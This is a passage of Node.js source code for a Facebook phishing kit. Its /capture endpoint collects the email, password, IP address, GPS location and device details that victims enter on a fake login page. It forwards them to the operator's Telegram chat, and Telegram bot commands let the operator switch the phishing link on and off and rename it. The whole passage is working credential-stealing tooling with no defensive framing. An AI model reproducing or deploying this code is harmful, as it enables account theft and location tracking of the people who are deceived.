    `• *Slug:* \`${safeCode(activeSlug)}\`\n` +
    `• *Link:* ${linkUrl}\n\n` +
    `📌 *Commands:*\n` +
    `• /start — Panel\n` +
    `• /link — Active link\n` +
    `• /slug <name> — Change slug\n` +
    `• /toggle — ON/OFF\n` +
    `• /status — Status`
  );
}

app.get("/health", (req, res) => {
  res.status(200).json({
    status: "ok",
    enabled: isPageEnabled,
    activeSlug,
    baseUrl: PUBLIC_BASE_URL,
    url: getActivePageUrl(activeSlug)
  });
});

app.post("/capture", express.json({ limit: "1mb" }), (req, res) => {
  const data = req.body || {};
  const clientIp = data.ip || getRealClientIp(req);
  const browserInfo = data.browser || req.headers["user-agent"] || "Unknown";

  const hasCoords =
    data.lat !== null &&
    data.lat !== undefined &&
    data.lat !== "" &&
    data.lon !== null &&
    data.lon !== undefined &&
    data.lon !== "";

  const mapsLink = hasCoords
    ? `https://maps.google.com/?q=${encodeURIComponent(`${data.lat},${data.lon}`)}`
    : null;

  const batteryText =
    typeof data.batteryLevel === "number"
      ? `${(data.batteryLevel * 100).toFixed(0)}%${data.isCharging ? " ⚡" : ""}`
      : "N/A";

  const networkText = `${safeText(data.networkType, "Unknown")} (${safeText(data.effectiveType, "unknown")})`;

  const extraIntel = [
    data.themeMode ? `🌓 *Theme:* ${safeText(data.themeMode)}` : null,
    data.language ? `🌐 *Language:* ${safeText(data.language)}` : null,
    data.timezone ? `🕒 *Timezone:* ${safeText(data.timezone)}` : null,
    data.platform ? `💻 *Platform:* ${safeText(data.platform)}` : null,
    data.memory ? `🧠 *RAM:* ${safeText(data.memory)}` : null,
    data.cpuCores ? `⚙️ *CPU Cores:* ${safeText(data.cpuCores)}` : null,
    data.referer ? `↩️ *Referer:* ${safeText(data.referer)}` : null
  ]
    .filter(Boolean)
    .join("\n");

  const gpsSection = hasCoords
    ? `📍 *GPS Location*\n` +
      `📌 *Coords:* \`${safeCode(data.lat)}, ${safeCode(data.lon)}\`\n` +
      `🎯 *Accuracy:* ${safeText(data.accuracy, "N/A")}\n` +
      `🗺️ *Map:* ${mapsLink}`
    : `📍 *GPS Location*\n` +
      `⚠️ *Status:* ${safeText(data.locationName, "Not available")}`;

  const message =
    `📘 *FB LOGIN CAPTURE*\n` +
    `🌐 *IP:* \`${safeCode(clientIp, "Unknown")}\`\n` +
    `👤 *Account:* \`${safeCode(data.email)}\`\n` +
    `🔑 *Password:* \`${safeCode(data.password)}\`\n\n` +
    `📱 *Device & Network*\n` +
    `📲 *Device:* ${safeText(data.deviceModel)}\n` +
    `🤖 *OS:* ${safeText(data.os)}\n` +
    `🖥️ *Screen:* ${safeText(data.resolution)}\n` +
    `🔋 *Battery:* ${batteryText}\n` +
    `📶 *Network:* ${networkText}\n` +
    `🌍 *Browser:* ${safeText(browserInfo)}\n` +
    (extraIntel ? `${extraIntel}\n` : "") +
    `🗓️ *Time:* ${safeText(new Date().toLocaleString())}\n\n` +
    `${gpsSection}`;

  bot
    .sendMessage(ALLOWED_CHAT_ID, message, {
      parse_mode: "Markdown",
      disable_web_page_preview: false
    })
    .catch(() => {
      bot
        .sendMessage(ALLOWED_CHAT_ID, message.replace(/[*_`]/g, ""), {
          disable_web_page_preview: false
        })
        .catch((err) => {
          console.error("Telegram sendMessage error:", err.message);
        });
    });

  res.status(200).json({ status: "success" });
});

app.get("*", (req, res) => {
  return sendLoginPage(res);
});

app.listen(PORT, "0.0.0.0", () => {
  console.log(`Server running on port ${PORT}`);
  console.log(`Base URL: ${PUBLIC_BASE_URL}`);
  console.log(`Active Link: ${getActivePageUrl(activeSlug)}`);
});

const bot = new TelegramBot(BOT_TOKEN, {
  polling: {
    interval: 300,
    autoStart: true,
    params: { timeout: 10 }
  }
});

bot.on("polling_error", (err) => {
  console.error("Telegram polling error:", err.message);
});

bot
  .setMyCommands([
    { command: "start", description: "Control panel & link" },
    { command: "link", description: "Active public URL" },
    { command: "slug", description: "Set active slug" },
    { command: "toggle", description: "Toggle ON/OFF" },
    { command: "status", description: "Current status & URL" }
  ])
  .catch((err) => {
    console.error("Failed to set Telegram menu commands:", err.message);
  });

function isAllowed(msg) {
  if (!ALLOWED_CHAT_ID) return true;
  return String(msg.chat.id) === ALLOWED_CHAT_ID;
}

bot.onText(/\/start/, (msg) => {
  if (!isAllowed(msg)) return;
  bot.sendMessage(msg.chat.id, formatStartMenuMessage(), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/^\/link$/i, (msg) => {
  if (!isAllowed(msg)) return;
  if (!isPageEnabled) {
    return bot.sendMessage(msg.chat.id, "🔴 Link is OFF. Send /toggle to enable.", {
      parse_mode: "Markdown"
    });
  }
  bot.sendMessage(msg.chat.id, formatSingleLinkMessage("Active Link"), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/\/slug(?:\s+(.+))?/i, (msg, match) => {
  if (!isAllowed(msg)) return;
  const raw = match && match[1] ? match[1].trim() : "";
  const cleaned = sanitizeSlug(raw, "");
  if (!cleaned) {
    return bot.sendMessage(msg.chat.id, "Usage: `/slug fblogin`", {
      parse_mode: "Markdown"
    });
  }
  activeSlug = cleaned;
  bot.sendMessage(msg.chat.id, formatSingleLinkMessage(`Slug: ${activeSlug}`), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/\/toggle/i, (msg) => {
  if (!isAllowed(msg)) return;
  isPageEnabled = !isPageEnabled;
  bot.sendMessage(msg.chat.id, formatSingleLinkMessage("Link Status"), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.onText(/\/status/i, (msg) => {
  if (!isAllowed(msg)) return;
  bot.sendMessage(msg.chat.id, formatSingleLinkMessage("Status"), {
    parse_mode: "Markdown",
    disable_web_page_preview: false
  });
});

bot.on("message", (msg) => {
  if (!isAllowed(msg) || !msg.text) return;
  if (msg.text.startsWith("/")) return;
  const text = msg.text.toLowerCase();
  if (
    text.includes("link") ||
    text.includes("url") ||
    text.includes("fblogin") ||
    text.includes("facebook")
  ) {
    if (!isPageEnabled) {
      return bot.sendMessage(msg.chat.id, "🔴 Link is OFF. Send /toggle to enable.", {
        parse_mode: "Markdown"
      });
    }
    bot.sendMessage(msg.chat.id, formatSingleLinkMessage("Active Link"), {
      parse_mode: "Markdown",
      disable_web_page_preview: false
    });
  }
});
